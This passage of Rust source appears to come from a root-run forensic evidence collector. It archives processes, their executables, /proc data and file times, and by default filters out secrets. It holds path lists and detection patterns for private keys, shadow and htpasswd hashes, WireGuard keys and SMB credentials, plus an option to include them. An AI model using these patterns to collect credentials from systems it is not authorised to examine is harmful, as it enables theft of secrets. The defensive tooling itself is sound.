const SECRET_DIRS: &[&str] = &["/etc/ssl/private/", "/etc/pki/tls/private/", "/etc/letsencrypt/accounts/", "/etc/letsencrypt/keys/", "/etc/wireguard/", "/etc/NetworkManager/system-connections/"];
/// What stands between the first two $ of a hash in a line such as shadow(5)'s or .htpasswd's (crypt(5)).
const HASHES: &[&str] = &["1", "2a", "2b", "2y", "5", "6", "7", "y", "gy", "apr1", "argon2i", "argon2d", "argon2id"];

/// Whether this is a file for passwords by its path. A name counts where programs look for them, not in a
/// temporary directory, where anybody can choose it.
pub(super) fn password_file(path: &str) -> bool {
    let Some((dir, n)) = path.rsplit_once('/').filter(|_| !TEMPORARY.iter().any(|t| path.starts_with(t))) else { return false };
    dir == "/etc" && (n.starts_with("shadow") || n.starts_with("gshadow")) || dir == "/etc/security" && n.starts_with("opasswd") || n.contains("htpasswd") || n.starts_with("sasl_passwd") || PASSWORDS.contains(&n) || crate::engine::secret_file(path)
}

/// Why this file isn't copied unless secrets are asked for, by its path and by what its first [`START`]
/// bytes hold, and whether its checksum is noted; None for one that is copied. What a file holds counts
/// everywhere but in the logs and the histories: those record what others say, and a line in one mustn't
/// keep it out.
fn secret(path: &[u8], start: &[u8]) -> Option<(&'static str, bool)> {
    let p = String::from_utf8_lossy(path);
    let (dir, n) = p.rsplit_once('/')?;
    if password_file(&p) {
        return Some(("a password file", false));
    }
    if !TEMPORARY.iter().any(|t| p.starts_with(t)) {
        let private = n.starts_with("ssh_host_") || dir.ends_with("/.ssh") && n.starts_with("id_");
        // a file named x.key holds a public one if its first line says so
        let public = || start.split(|b| *b == b'\n').next().map(String::from_utf8_lossy).is_some_and(|l| l.contains("PUBLIC KEY") || l.contains("CERTIFICATE"));
        if private && !n.ends_with(".pub") || p.starts_with("/etc/") && n.ends_with(".key") && !public() || SECRET_DIRS.iter().any(|d| p.starts_with(d)) {
            return Some(("a private key or a password by its place and name", false));
        }
    }
    // PKCS #12, Java's own key store, Kerberos keys: by their first byte too
    if [".p12", ".pfx", ".jks", ".keytab"].iter().any(|e| n.ends_with(e)) && matches!(start.first(), Some(0x30 | 0xfe | 0x05)) {
        return Some(("a store of private keys", false));
    }
    if p.starts_with("/var/log/") || p.starts_with("/run/log/") || is_history(n) || start.starts_with(b"\x7fELF") {
        return None;
    }
    let text = String::from_utf8_lossy(start);
    if holds_key(&text) || holds_wireguard_key(&text, p.starts_with("/etc/netplan/")) {
        Some(("it looks like it holds a private key", true))
    } else if holds_hash(&text) {
        Some(("it looks like it holds password hashes", true))
    } else {
        is_smb_login(&text).then_some(("it looks like the login of an SMB share", false))
    }
}

/// The characters of base64, and of a key in hexadecimal.
fn base64(c: char) -> bool {
    c.is_ascii_alphanumeric() || "+/=".contains(c)
}

/// How much of a text behind the line that begins a key is searched for the key itself.
const KEY_START: usize = 4 << 10;

/// Whether a private key stands in the text: the line that begins one ([`crate::engine::is_private_key`]),
/// and the key behind it, or at least the line that ends one. The first line alone is a mention, as in a
/// script that looks for keys, and a comment with it must not keep a script out of the archive. In the
/// middle of a line, as in JSON, between a program's quotes or behind a comment sign, it takes the key.
fn holds_key(text: &str) -> bool {
    let line = |at: usize| text[at..].char_indices().nth(100).map_or(&text[at..], |(i, _)| &text[at..at + i]);
    let ends = text.rmatch_indices("-----END ").find(|(i, _)| crate::engine::is_private_key(line(*i))).map_or(0, |(i, _)| i);
    let key = |at: usize| {
        // "-----BEGIN X PRIVATE KEY-----", and "---- BEGIN SSH2 ENCRYPTED PRIVATE KEY ----"
        let (before, first) = (text[..at].trim_end_matches([' ', '-']).trim_end_matches([' ', '\t']), line(at));
        let Some(n) = first.find("----").map(|i| first.len() - first[i..].trim_start_matches('-').len()) else { return false };
        if !crate::engine::is_private_key(&first[..n]) {
            return false;
        }
        // Between the first line and the last one of a key no script has anything of its own
        let within = text[at + n..].find("----").filter(|i| text[at + n + i..].trim_start_matches('-').starts_with("END ")).map_or("", |i| &text[at + n..at + n + i]);
        if within.split(|c| !base64(c)).any(is_key_part) {
            return true;
        }
        // up to the line that ends it, or that begins another one. What stands around the lines of the key and
        // for their ends (quotes, comment signs, \n, a header) is none of its characters, or too short
        let end = (at + n + KEY_START..text.len()).find(|i| text.is_char_boundary(*i)).unwrap_or(text.len());
        let body = text[at + n..end].split("----").next().unwrap_or("");
        // (JSON may write / and + otherwise)
        let flat = body.replace("\\/", "/").replace("\\u002B", "+").replace("\\u002b", "+").replace("\\u002F", "/").replace("\\u002f", "/");
        // OpenVPN's is written in hexadecimal digits, and an encrypted one says what it is encrypted with; anywhere
        // else such a number is a checksum or an ID
        let hex = first[..n].contains("OpenVPN") || body.contains("DEK-Info");
        let part = |s: &str| is_key_part(s) && (hex || !s.bytes().all(|b| b.is_ascii_hexdigit()));
        // (base64 has its = at the end: `sum=9f86...` is a name and a number)
        let runs: Vec<&str> = flat.split(|c| c == '=' || !base64(c)).filter(|s| s.len() >= 12).collect();
        let mut parts: Vec<&str> = runs.iter().copied().filter(|r| part(r)).collect();
        parts.sort_unstable();
        parts.dedup();
        // a long name with a digit in it is no key where it stands alone: checkEveryKeyOfThisServer2. When in doubt
        // it is one
        if parts.len() > 1 || parts.iter().any(|p| hex || p.len() >= 40 || !is_name(p)) || runs.windows(2).any(|w| w.iter().any(|r| part(r))) {
            return true;
        }
        if !before.is_empty() && !before.ends_with('\n') {
            return false;
        }
        let body = body.trim_start();
        let key = body.split(|c| !base64(c)).next().unwrap_or("");
        // "Proc-Type: 4,ENCRYPTED", "Comment: ..."
        let header = body.split([':', '\n']).next().is_some_and(|n| body[n.len()..].starts_with(": ") && n.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'-'));
        at < ends || header || !key.is_empty() && body[key.len()..].chars().next().is_none_or(|c| c.is_whitespace() || c == '\\')
    };
    // the same in base64 once more, as in a kubeconfig: "-----BEGIN ", and PRIVATE KEY from its first, second or third
    // byte on
    let encoded = |at: usize| ["UFJJVkFURSBLRV", "QUklWQVRFIEtFW", "BSSVZBVEUgS0VZ"].iter().any(|k| line(at).contains(k));
    text.trim_start().starts_with("PuTTY-User-Key-File-") || text.match_indices("LS0tLS1CRUdJTi").any(|(i, _)| encoded(i)) || text.match_indices("BEGIN ").any(|(i, _)| text[..i].trim_end_matches(' ').ends_with("----") && key(i))
}

/// Whether these characters of base64 or of a hexadecimal number, with others around them, are a line of a key, or
/// most of one, and no word, no path and no ruler.
fn is_key_part(s: &str) -> bool {
    let has = |is: fn(&u8) -> bool| s.as_bytes().iter().any(is);
    let (digit, n) = (has(u8::is_ascii_digit), s.bytes().filter(u8::is_ascii_alphanumeric).count());
    let mixed = digit && has(u8::is_ascii_uppercase) && has(u8::is_ascii_lowercase);
    n >= 24 && mixed || (n >= 40 || n >= 32 && digit) && !s.contains('/')
}

/// Whether so many letters and digits read as words that follow each other, as in the name of a function: in a key a
/// letter is as often as not of another kind than the one before it.
fn is_name(s: &str) -> bool {
    let kind = |b: u8| if b.is_ascii_digit() { 0 } else { 1 + u8::from(b.is_ascii_lowercase()) };
    let turns = s.as_bytes().windows(2).filter(|w| kind(w[0]) != kind(w[1]) && !(w[0].is_ascii_uppercase() && w[1].is_ascii_lowercase())).count();
    s.bytes().all(|b| b.is_ascii_alphanumeric()) && turns <= s.len() / 4
}

/// Whether one of WireGuard's keys stands in the text, as systemd-networkd and wg(8) write them: a name, and 32
/// bytes in base64. netplan has other names for them.
fn holds_wireguard_key(text: &str, netplan: bool) -> bool {
    let names: &[&str] = if netplan { &["privatekey", "presharedkey", "key", "private", "shared"] } else { &["privatekey", "presharedkey"] };
    text.lines().filter_map(|l| l.split_once(['=', ':'])).any(|(name, v)| {
        let v = v.split_whitespace().next().unwrap_or("").trim_matches(['"', '\'']);
        v.len() == 44 && v.ends_with('=') && v.chars().all(base64) && names.iter().any(|n| name.trim_start_matches([' ', '\t', '-']).trim_end().eq_ignore_ascii_case(n))
    })
}

/// Whether a password hash stands in the text, as in shadow(5), an .htpasswd, or a setting such as cloud-init's
/// `passwd: $6$...`: at the start of a word one of the marks, then a salt, and a hash as long as hashes are.
fn holds_hash(text: &str) -> bool {
    let long = |s: &str| s.bytes().take_while(|b| b.is_ascii_alphanumeric() || b"./+".contains(b)).count() >= 20;
    let mut at = 0;
    while let Some(i) = text[at..].find('$').map(|i| at + i) {
        // the word from here on, which is read once: how many parts came since a mark, and whether one may start
        at = text[i..].find(|c: char| !(c.is_ascii_alphanumeric() || "$./+=,-_".contains(c))).map_or(text.len(), |n| i + n);
        let (mut since, mut starts) = (None, !text[..i].ends_with(|c: char| c.is_ascii_alphanumeric() || "./".contains(c)));
        for part in text[i + 1..at].split('$') {
            if since.is_some_and(|n| n > 0) && long(part) {
                return true;
            }
            since = if starts && HASHES.contains(&part) { Some(0) } else { since.map(|n| n + 1) };
            starts = part.ends_with(['+', '=', ',', '-', '_']);
        }
    }
    false
}

/// Whether it is what credentials= of an SMB mount names (mount.cifs(8)), wherever fstab(5) has it: a name
/// and a password, and nothing else.
fn is_smb_login(text: &str) -> bool {
    let mut lines = text.lines().map(str::trim).filter(|l| !l.is_empty() && !l.starts_with('#')).map(|l| l.split_once('=').map_or("", |(n, _)| n.trim_end())).peekable();
    let is = |n: &str, of: &[&str]| of.iter().any(|o| n.eq_ignore_ascii_case(o));
    const PASSWORD: &[&str] = &["password", "pass", "password2"];
    let mut has = false;
    lines.peek().is_some() && lines.all(|n| { has |= is(n, PASSWORD); is(n, PASSWORD) || is(n, &["username", "user", "domain", "dom", "workgroup"]) }) && has
}

/// Whether a file of a home is the history of a shell or a console by its name.
fn is_history(name: &str) -> bool {
    name.contains("history") || name == ".histfile"
}

/// Which files of a home are copied, by the path below it ([`Archive::tree`]).
fn of_home(rel: &[u8], dir: bool) -> Option<u64> {
    let below = |a: &[u8], b: &[u8]| a.strip_prefix(b).is_some_and(|r| r.is_empty() || r[0] == b'/');
    if HOME_DIRS.iter().any(|d| below(rel, d.as_bytes()) || dir && below(d.as_bytes(), rel)) {
        return Some(FILE_MAX);
    }
    let dot = !dir && rel.starts_with(b".") && !rel.contains(&b'/');
    dot.then(|| if is_history(&String::from_utf8_lossy(rel)) { FILE_MAX } else { DOT_FILE })
}

/// What `f` answers, on a thread of its own: neither a program of the machine nor the reading of all its logs asks
/// whether anybody still waits. Given up on, it is left behind, and ends by itself. None: it broke off, or there
/// was no thread to be had, as on a machine that somebody has filled with processes.
fn aside<T: Send + 'static>(f: impl FnOnce() -> T + Send + 'static) -> io::Result<Option<T>> {
    let (tx, rx) = std::sync::mpsc::channel();
    let job = crate::progress::job();
    let started = std::thread::Builder::new().spawn(move || {
        crate::progress::enter(job);
        let _ = tx.send(f());
    });
    if started.is_err() {
        return Ok(None);
    }
    loop {
        match rx.recv_timeout(std::time::Duration::from_millis(100)) {
            Ok(v) => return Ok(Some(v)),
            Err(std::sync::mpsc::RecvTimeoutError::Timeout) => go_on()?,
            Err(_) => return Ok(None),
        }
    }
}

/// [`aside`] for what needs the machine's context; scripted ones stay where they are.
fn ask<T: Send + 'static>(ctx: &Ctx, f: impl FnOnce(&Ctx) -> T + Send + 'static) -> io::Result<Option<T>> {
    if ctx.is_fake() {
        return Ok(Some(f(ctx)));
    }
    let family = ctx.family;
    aside(move || f(&Ctx::system(family)))
}

/// One running program, however many processes run it.
#[derive(Default)]
struct Program {
    /// Its processes, and the account of the first.
    pids: Vec<i32>,
    uid: u32,
    /// Where the kernel says it was started from.
    exe: Vec<u8>,
    /// Its device and inode, and its size.
    id: (u64, u64),
    size: u64,
    /// Its file is gone, or it never had one.
    gone: bool,
    /// Its SHA-256, once it was read to its end, and its MD5 where dpkg has that one on record.
    sum: String,
    md5: String,
    /// What became of it: copied whole, cut or left out, and why.
    fate: String,
}

impl Program {
    /// Why it is copied whoever installed it: it is gone when its process ends, or when somebody tidies up.
    fn fleeting(&self) -> Option<&'static str> {
        if self.exe.starts_with(b"/memfd:") {
            Some("it exists only in memory")
        } else if self.gone {
            Some("its file was deleted")
        } else {
            TEMPORARY.iter().any(|d| self.exe.starts_with(d.as_bytes())).then_some("it runs from a temporary directory")
        }
    }
}

/// The running program of a process, opened to read.
fn exe_of(pid: i32) -> io::Result<File> {
    hash::open_quietly(Path::new(&format!("/proc/{pid}/exe")))
}

/// Every process: its line of the table up to the program's checksum, which program, and its command line.
type Row = (String, Option<usize>, String);

/// The processes and the programs they run, from /proc.
fn running(secrets: bool) -> io::Result<(Vec<Row>, Vec<Program>)> {
    let names = crate::sys::proc::user_names();
    let boot = crate::util::read("/proc/stat").lines().find_map(|l| l.strip_prefix("btime ").and_then(|t| t.trim().parse::<u64>().ok())).unwrap_or(0);
    let tck = crate::sys::proc::clk_tck().max(1);
    let (mut rows, mut programs) = (Vec::new(), Vec::<Program>::new());
    let mut known: HashMap<(u64, u64), usize> = HashMap::new();
    for pid in crate::sys::proc::pids() {
        go_on()?;
        let Some(s) = crate::sys::proc::stat(pid) else { continue };
        let uid = std::fs::metadata(format!("/proc/{pid}")).map(|m| m.uid()).unwrap_or(u32::MAX);
        let link = std::fs::read_link(format!("/proc/{pid}/exe")).map(|l| std::os::unix::ffi::OsStringExt::into_vec(l.into_os_string())).unwrap_or_default();
        let (exe, deleted) = link.strip_suffix(b" (deleted)").map_or((&link[..], false), |e| (e, true));
        let m = std::fs::metadata(format!("/proc/{pid}/exe")).ok();
        let gone = deleted || m.as_ref().is_some_and(|m| m.nlink() == 0);
        let at = m.map(|m| {
            let i = *known.entry((m.dev(), m.ino())).or_insert_with(|| {
                programs.push(Program { uid, exe: exe.to_vec(), id: (m.dev(), m.ino()), size: m.len(), gone, ..Program::default() });
                programs.len() - 1
            });
            programs[i].pids.push(pid);
            i
        });
        let cmd = crate::sys::proc::command_line(pid);
        let cmd = if secrets { cmd } else { crate::report::process::shown_command(pid, &cmd) };
        let user = names.get(&uid).cloned().unwrap_or_else(|| uid.to_string());
        rows.push((format!("{pid}\t{}\t{user}\t{}\t{}\t{}\t{}", s.2, s.1, iso_utc(boot + s.6 / tck), shown(exe), if gone { "yes" } else { "" }), at, sanitize(&cmd)));
    }
    Ok((rows, programs))
}

/// Copy the programs for which `why` has a reason, each once, from the first of its processes that still runs
/// it (`open`). Every account has its own share: fifty copies started from /tmp don't keep another account's
/// deleted program out.
fn save_programs(a: &mut Archive, programs: &mut [Program], shares: &mut HashMap<u32, Share>, why: &dyn Fn(&Program) -> Option<String>, open: &dyn Fn(i32) -> io::Result<File>) -> io::Result<()> {
    for p in programs.iter_mut().filter(|p| p.fate.is_empty()) {
        go_on()?;
        let Some(why) = why(p) else { continue };
        let (began, what) = (now_epoch(), shown(&p.exe));
        let same = |f: &File| f.metadata().is_ok_and(|m| (m.dev(), m.ino()) == p.id);
        let Some((pid, mut f)) = p.pids.iter().find_map(|pid| open(*pid).ok().filter(same).map(|f| (*pid, f))) else {
            p.fate = format!("not copied, {why}: none of its processes runs it any more");
            a.miss(&what, "its processes ended before it was copied");
            continue;
        };
        let m = f.metadata()?;
        let share = shares.entry(p.uid).or_insert_with(|| Share::of(PROGRAMS_EACH));
        let spare = if p.fleeting().is_some() { ROOM_FLEETING } else { ROOM };
        if let Some(no) = a.over(m.len(), FILE_MAX, share, spare) {
            p.fate = format!("not copied, {why}: {no}");
            a.miss(&format!("the program of process {pid}, {what}"), no);
            continue;
        }
        let file = p.exe.rsplit(|b| *b == b'/').next().unwrap_or_default();
        let name = format!("volatile/programs/{pid}-{}", file.iter().take(60).map(|b| if b.is_ascii_alphanumeric() || b"._-".contains(b) { *b as char } else { '_' }).collect::<String>());
        let (sum, cut) = a.copy(&mut f, &m, Vec::new(), name.as_bytes(), spare)?;
        share.bytes -= m.len();
        match cut {
            None => {
                a.step(began, &format!("copied the program of process {pid}, {what} ({why})"), &fmt_bytes(m.len()));
                (p.sum, p.fate) = (sum, format!("copied whole as {name}: {why}"));
            }
            Some(c) => {
                p.fate = format!("copied in part as {name}: {why}; {c}");
                a.miss(&format!("the program of process {pid}, {what}"), c);
            }
        }
    }
    Ok(())
}

/// The table of the processes, with the checksum of each program: worked out here for the ones not copied
/// yet, with their `md5` where it is asked for.
fn process_table(a: &mut Archive, rows: &[Row], programs: &mut [Program], md5: bool) -> io::Result<()> {
    let began = now_epoch();
    let mut read: HashMap<u32, u64> = HashMap::new();
    for p in programs.iter_mut().filter(|p| p.sum.is_empty()) {
        let left = read.entry(p.uid).or_insert(HASHED_EACH);
        if p.size > *left {
            a.miss(&format!("the checksum of {}", shown(&p.exe)), format!("the programs of its account are larger than {} together", fmt_bytes(HASHED_EACH)));
            continue;
        }
        *left -= p.size;
        let sums = p.pids.iter().find_map(|pid| exe_of(*pid).ok()).map(|mut f| hash::sums_of(&mut f, p.size, [md5, false, true], |_| Ok(())));
        go_on()?;
        match sums {
            Some(Ok(s)) => (p.sum, p.md5) = (s.sha256, s.md5),
            Some(Err(e)) => a.miss(&format!("the checksum of {}", shown(&p.exe)), e.to_string()),
            None => {}
        }
    }
    let mut t = String::from("PID\tPPID\tUSER\tSTATE\tSTARTED (UTC)\tPROGRAM\tDELETED\tSHA256\tCOMMAND\n");
    for (line, program, cmd) in rows {
        t.push_str(&format!("{line}\t{}\t{cmd}\n", program.map_or("", |i| &programs[i].sum)));
    }
    a.text("volatile/processes/processes.tsv", t.as_bytes())?;
    a.step(began, "listed the processes from /proc", &format!("{} processes", rows.len()));
    Ok(())
}

/// What the kernel shows of each process, as text.
fn process_files(a: &mut Archive, pids: &[i32], secrets: bool) -> io::Result<()> {
    let began = now_epoch();
    let mut shares: HashMap<u32, Share> = HashMap::new();
    let mut n = 0;
    for pid in pids {
        go_on()?;
        let Ok(m) = std::fs::metadata(format!("/proc/{pid}")) else { continue };
        let share = shares.entry(m.uid()).or_insert_with(|| Share::of(PROC_EACH));
        if share.bytes == 0 {
            a.miss(&format!("the files of process {pid}"), format!("the processes of its account gave {} already", fmt_bytes(PROC_EACH)));
            continue;
        }
        let mut all = String::new();
        for f in ["status", "cgroup", "maps", "mountinfo", "limits", "stack", "wchan"] {
            let (b, cut) = crate::sys::proc::strings(format!("/proc/{pid}/{f}"), PROC_FILE).unwrap_or_default();
            if !b.trim_ascii().is_empty() {
                all.push_str(&format!("== {f}{}\n{}\n", if cut { " (its start)" } else { "" }, String::from_utf8_lossy(&b)));
            }
        }
        let to = |p: &str| std::fs::read_link(p).map(|p| shown(p.as_os_str().as_encoded_bytes())).unwrap_or_default();
        for l in ["exe", "cwd", "root"] {
            all.push_str(&format!("== {l} -> {}\n", to(&format!("/proc/{pid}/{l}"))));
        }
        let (list, open, listed) = descriptors(Path::new(&format!("/proc/{pid}/fd")), PROC_FILE.min(share.bytes as usize))?;
        if listed < open {
            a.miss(&format!("the open files of process {pid}"), format!("it has {open}, and only {listed} of them are listed"));
        }
        all.push_str(&format!("== fd{}\n{list}", if listed < open { " (its start)" } else { "" }));
        if let Ok((env, _)) = crate::sys::proc::strings(format!("/proc/{pid}/environ"), crate::sys::proc::ENV_MAX) {
            all.push_str(if secrets { "== environ\n" } else { "== environ (names only)\n" });
            for v in env.split(|b| *b == 0).filter(|v| !v.is_empty()) {
                let v = String::from_utf8_lossy(v);
                all.push_str(if secrets { &v } else { v.split('=').next().unwrap_or("") });
                all.push('\n');
            }
        }
        share.bytes = share.bytes.saturating_sub(all.len() as u64);
        a.text(&format!("volatile/processes/{pid}.txt"), all.as_bytes())?;
        n += 1;
    }
    a.step(began, "copied each process's files from /proc", &format!("{n} processes"));
    Ok(())
}

/// What the descriptors in this directory lead to, up to `most` bytes of it; how many there are, and how many
/// are listed. An account can open half a million of them, each on a path of 4096 bytes.
fn descriptors(dir: &Path, most: usize) -> io::Result<(String, usize, usize)> {
    let (mut list, mut open, mut listed) = (String::new(), 0, 0);
    for e in std::fs::read_dir(dir).into_iter().flatten().flatten() {
        go_on()?;
        open += 1;
        if list.len() < most {
            let to = std::fs::read_link(e.path()).map(|p| shown(p.as_os_str().as_encoded_bytes())).unwrap_or_default();
            list.push_str(&format!("{} -> {to}\n", e.file_name().to_string_lossy()));
            listed += 1;
        }
    }
    Ok((list, open, listed))
}

/// What a running program is known by here: its device and inode.
type Id = (u64, u64);

/// What is said of the programs that run, (which one, its path, its MD5, its SHA-256) of each: Ok: the
/// package's own file, which isn't copied. Err: why it is copied: it belongs to no package, or it isn't
/// what the package installed. (Written over in place, a file keeps its inode: only its content tells.)
fn whose(ctx: &Ctx, asked: &[(Id, Vec<u8>, String, String)]) -> HashMap<Id, Result<String, String>> {
    let mut out: HashMap<Id, Result<String, String>> = asked.iter().map(|(id, exe, ..)| (*id, package_of(ctx, exe, *id).map_err(String::from))).collect();
    let owned: Vec<_> = asked.iter().filter_map(|x| Some((x, out.get(&x.0)?.clone().ok()?))).collect();
    let files: Vec<(String, String)> = owned.iter().map(|((_, exe, ..), pkg)| (pkg.clone(), String::from_utf8_lossy(exe).into_owned())).collect();
    for (((id, _, md5, sha256), pkg), sums) in owned.into_iter().zip(super::file::recorded(ctx, &files)) {
        // by its length, the recorded checksum says which one it is
        let mine = |s: &str| [md5, sha256].into_iter().find(|m| !m.is_empty() && m.len() == s.len());
        let same: Vec<bool> = sums.iter().filter_map(|s| Some(mine(s)? == s)).collect();
        out.insert(*id, if same.contains(&true) {
            Ok(format!("a file of the package {pkg}, as it was installed"))
        } else if same.is_empty() {
            Ok(format!("a file of the package {pkg}; there is nothing on record to compare its content with"))
        } else {
            Err(format!("its content isn't what the package {pkg} installed"))
        });
    }
    out
}

/// Whose file a running program is, for what is said of one that isn't copied: Ok(package). Err: why it is copied,
/// since it belongs to none. The file of that name has to be the one that runs: a container has a file of its own
/// under the same name.
pub(crate) fn package_of(ctx: &Ctx, exe: &[u8], id: Id) -> Result<String, &'static str> {
    let path = String::from_utf8_lossy(exe);
    if !std::fs::metadata(ctx.root.p(&path)).is_ok_and(|m| (m.dev(), m.ino()) == id) {
        return Err("it runs from another file system than this one's, as in a container, or its file was replaced");
    }
    match ctx.owner(&path) {
        Some(Some(pkg)) => Ok(pkg),
        Some(None) => Err("no package installed it"),
        None => Err("there is no package database to ask about it"),
    }
}

/// Collect as `o` says. `say` is told what is being done.
pub fn collect(ctx: &Ctx, o: &Order, say: &dyn Fn(&str)) -> Result<Done, String> {
    let began = now_epoch();
    if !ctx.is_root {
        return Err("collecting evidence needs root: another account sees only its own part".into());
    }
    if !o.dir.starts_with('/') {
        return Err("the directory for the archive: a whole path, starting with /".into());
    }
    if o.dir == DIR {
        ctx.root.mkdir(DIR, 0o700).map_err(|e| format!("{DIR}: {e}"))?;
    }
    let dir = ctx.root.p(&o.dir);
    let target = OpenOptions::new().read(true).custom_flags(libc::O_DIRECTORY).open(&dir).map_err(|_| format!("{} isn't a directory: mount the disk or make it first", o.dir))?;
    // the directory held open, whatever its name leads to later
    let held = PathBuf::from(format!("/proc/self/fd/{}", target.as_raw_fd()));
    let dir = if held.exists() { held } else { dir };
    let host: String = crate::util::read_trim("/proc/sys/kernel/hostname").chars().map(|c| if c.is_ascii_alphanumeric() || c == '-' { c } else { '_' }).take(40).collect();
    let top = format!("evidence-{host}-{}", crate::util::compact_utc(began));
    let packs = crate::util::which("gzip");
    let name = format!("{top}.tar{}", if packs { ".gz" } else { "" });
    // under another name until it is whole: a collection cut off by a power cut isn't taken for one
    let part = dir.join(format!("{name}.part"));
    let shown = |name: &str| format!("{}/{name}", o.dir.trim_end_matches('/'));
    let write = |e: io::Error| match e.kind() {
        io::ErrorKind::AlreadyExists => format!("{}.part is already there", shown(&name)),
        _ if e.to_string() == CANCELLED => "cancelled: nothing was kept".into(),
        _ => format!("writing {}: {}", shown(&name), plain_io(&e.to_string())),
    };
    // a new file, for root's eyes only: never over another archive, never through a link
    let file = OpenOptions::new().append(true).create_new(true).mode(0o600).open(&part).map_err(write)?;
    let mut a = Archive::new(file, packs, target, o, top.clone());
    let mut finish = || -> io::Result<hash::Sums> {
        fill(ctx, o, say, &mut a, began)?;
        // on the disk before anybody is told that it is safe to go on
        a.file.sync_all()?;
        say("working out the archive's checksum");
        hash::sums_of(&mut hash::open_quietly(&part)?, u64::MAX, [false, false, true], |_| Ok(()))
    };
    let sums = match finish() {
        Ok(s) => s,
        Err(e) => {
            // half an archive looks like a whole one: take it away (by the directory that `a` holds open)
            let _ = std::fs::remove_file(&part);
            return Err(write(e));
        }
    };
    // from here on there is an archive: whatever fails now, it and its checksum are told
    let name = match settle(&a.target, &top, &name[top.len()..]) {
        Ok(n) => n,
        Err(e) => {
            let kept = format!("{name}.part");
            a.miss(&shown(&name), format!("the archive is whole, but it keeps the name {kept}: {e}"));
            kept
        }
    };
    let _ = a.target.sync_all();
    let beside = dir.join(format!("{name}.sha256"));
    let line = format!("{}  {name}\n", sums.sha256);
    let r = OpenOptions::new().write(true).create_new(true).mode(0o600).open(&beside).and_then(|mut f| f.write_all(line.as_bytes()).and_then(|()| f.sync_all()).inspect_err(|_| drop(std::fs::remove_file(&beside))));
    if let Err(e) = r {
        a.miss(&format!("{name}.sha256"), format!("the file with the archive's checksum couldn't be written ({e}): note the checksum yourself"));
    }
    Ok(Done { archive: shown(&name), sha256: sums.sha256, bytes: sums.bytes, members: a.members, missed: std::mem::take(&mut a.missed), seconds: now_epoch() - began })
}

/// Give the finished archive TOP.tar.gz.part its name, without the .part: which one. Where others can write
/// to the directory, somebody can read off the name while this runs and take it, and that mustn't cost the
/// evidence: the archive is TOP-2.tar.gz then, and so on.
fn settle(dir: &File, top: &str, end: &str) -> io::Result<String> {
    let part = CString::new(format!("{top}{end}.part"))?;
    for n in 1..100 {
        let name = if n == 1 { format!("{top}{end}") } else { format!("{top}-{n}{end}") };
        match rename_new((dir, &part), (dir, &CString::new(name.as_str())?)) {
            Err(e) if e.kind() == io::ErrorKind::AlreadyExists => {}
            r => return r.map(|()| name),
        }
    }
    Err(io::Error::other("the others are taken"))
}

/// Everything into the archive, in order. An error is one of writing, or that it was given up on.
fn fill(ctx: &Ctx, o: &Order, say: &dyn Fn(&str), a: &mut Archive, began: u64) -> io::Result<()> {
    // whose, when, with what: before anything else is touched
    let me = if ctx.root.is_real() { exe_of(std::process::id() as i32).and_then(|mut f| hash::sums_of(&mut f, u64::MAX, [false, false, true], |_| Ok(()))).map(|s| s.sha256).unwrap_or_default() } else { "not worked out in a test".into() };
    let line = |v: &str| if v.trim().is_empty() { "not given".to_string() } else { sanitize(v.trim()) };
    let case = format!(
        "Case                {}\nCollected by        {}\nWhy                 {}\nAccount             {}\nMachine             {}\nMachine ID          {}\nBoot ID             {}\nSystem              {}\nKernel              {}\nStarted (UTC)       {}\nStarted (local)     {}\nUp for              {} s\nProgram             ctrlpanel {}\nIts SHA-256         {me}\nSecrets             {}\n\nShell histories, logs and settings (/etc/fstab, a program's own files) are copied as they are, and can\nhold passwords somebody typed.\nnot-collected.tsv says what isn't in the archive, and why.\n\nTimes in this archive are UTC unless they say otherwise. volatile/time has what the clock's own\nkeeper says about its error. collection.log has every step, manifest.sha256 every member's checksum:\nafter unpacking, `sha256sum -c manifest.sha256` in the archive's directory checks them all.\n",
        line(&o.case),
        line(&o.examiner),
        line(&o.note),
        crate::util::actor(),
        crate::util::read_trim("/proc/sys/kernel/hostname"),
        crate::util::read_trim("/etc/machine-id"),
        crate::util::read_trim("/proc/sys/kernel/random/boot_id"),
        sanitize(ctx.root.read_string("/etc/os-release").unwrap_or_default().lines().find_map(|l| l.strip_prefix("PRETTY_NAME=")).unwrap_or("").trim_matches('"')),
        crate::util::read_trim("/proc/version"),
        iso_utc(began),
        crate::util::fmt_stamp(began as i64),
        crate::sys::proc::uptime_secs(),
        env!("CARGO_PKG_VERSION"),
        if o.secrets { "included: password files, private keys, environments" } else { "left out: known password files, files that look like they hold a private key or password hashes (within\n                    their first MiB), the values of environments, and passwords on command lines where an option,\n                    a name or the program says that they are one. No such list is complete" },
    );
    say("network and processes");
    a.part("the case and the kernel's own tables", |a| {
        a.text("case.txt", case.as_bytes())?;
        let t = now_epoch();
        for f in KERNEL_FILES {
            if let Ok(b) = std::fs::read(f) {
                a.text(&format!("volatile/kernel-files{f}"), &b)?;
            }
        }
        a.step(t, "read the kernel's own tables", &format!("{} files", KERNEL_FILES.len()));
        Ok(())
    })?;
    let mut programs = Vec::new();
    let mut shares = HashMap::new();
    if ctx.root.is_real() {
        // the network first: a connection lives for seconds
        a.part("what the machine says about its network", |a| COMMANDS[..10].iter().try_for_each(|(name, argv)| command(ctx, a, name, argv)))?;
        let (rows, found) = running(o.secrets)?;
        programs = found;
        // programs that exist only in memory or where they shouldn't: gone with the process
        let kept = a.parts.len();
        a.part("the programs that would be gone with their processes", |a| save_programs(a, &mut programs, &mut shares, &|p| p.fleeting().map(String::from), &exe_of))?;
        if a.parts.len() == kept {
            programs.iter_mut().filter(|p| !p.fate.is_empty()).for_each(|p| p.fate = "not copied: writing it failed".into());
        }
        a.part("the processes", |a| {
            process_table(a, &rows, &mut programs, ctx.family == crate::distro::Family::Debian)?;
            process_files(a, &pids_of(&rows), o.secrets)
        })?;
        a.part("what the machine says about itself", |a| {
            COMMANDS[10..].iter().try_for_each(|(name, argv)| {
                say(&format!("asking {}", argv[0]));
                command(ctx, a, name, argv)
            })
        })?;
    }

    say("the time line and what stands out");
    // the times of the files before anything reads more of them
    a.part("findings/bodyfile.txt", |a| {
        let t = now_epoch();
        let Some((text, note)) = ask(ctx, |c| super::timeline::bodyfile_of(&c.root))? else { a.miss("findings/bodyfile.txt", BROKE); return Ok(()) };
        a.text("findings/bodyfile.txt", text.as_bytes())?;
        let files = text.lines().filter(|l| !l.starts_with('#')).count();
        if let Some(note) = note {
            a.miss("findings/bodyfile.txt", note);
        }
        a.step(t, "listed the files with their times", &format!("{files} files"));
        Ok(())
    })?;
